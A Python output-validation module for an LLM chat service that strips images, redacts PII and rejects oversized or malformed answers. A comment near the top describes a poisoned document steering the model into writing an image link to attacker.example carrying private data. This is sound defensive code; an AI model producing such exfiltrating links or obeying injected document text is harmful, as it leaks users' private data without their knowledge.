"""Output validation: check the LLM output, remove images, redact PII, build the response."""

import re
from collections.abc import Sequence

from pydantic import ValidationError

from app import telemetry
from app.pii import redact_pii
from app.schemas import MAX_ANSWER_CHARS, ChatResponse, Source

# Many chat UIs download images automatically. A poisoned document that slips
# past the scanner could therefore make the model write
# ![x](https://attacker.example/?d=<private data>) and leak data with no click.
# The model's prompt cannot be trusted to prevent that, so images are removed
# here, in code. Plain links are kept (they need a click, and answers may
# legitimately cite a URL); that remaining risk is documented in the README.
_IMAGE = re.compile(r"!\[[^\]]*\]\([^)]*\)|!\[[^\]]*\]\[[^\]]*\]|<img\b[^>]*>", re.IGNORECASE)


class InvalidOutputError(Exception):
    """The LLM output was missing, malformed or too large."""


def strip_images(text: str) -> str:
    return _IMAGE.sub("[image removed]", text)


def build_response(raw_answer: object, sources: Sequence[Source] = ()) -> ChatResponse:
    """Turn raw LLM output into a validated, redacted ChatResponse.

    Fails closed: if anything is wrong we raise instead of returning
    unredacted or malformed text.
    """
    with telemetry.stage("output_validation"):
        if not isinstance(raw_answer, str) or not raw_answer.strip():
            telemetry.output_validation_failed("not_string")
            raise InvalidOutputError("output is not a non-empty string")
        # Check size first so we never run PII analysis on a huge payload.
        if len(raw_answer) > MAX_ANSWER_CHARS:
            telemetry.output_validation_failed("too_long")
            raise InvalidOutputError("output is too long")

        redacted = redact_pii(strip_images(raw_answer))
        try:
            return ChatResponse(answer=redacted, status="ok", sources=list(sources))
        except ValidationError:
            telemetry.output_validation_failed("schema")
            raise InvalidOutputError("output failed schema validation") from None
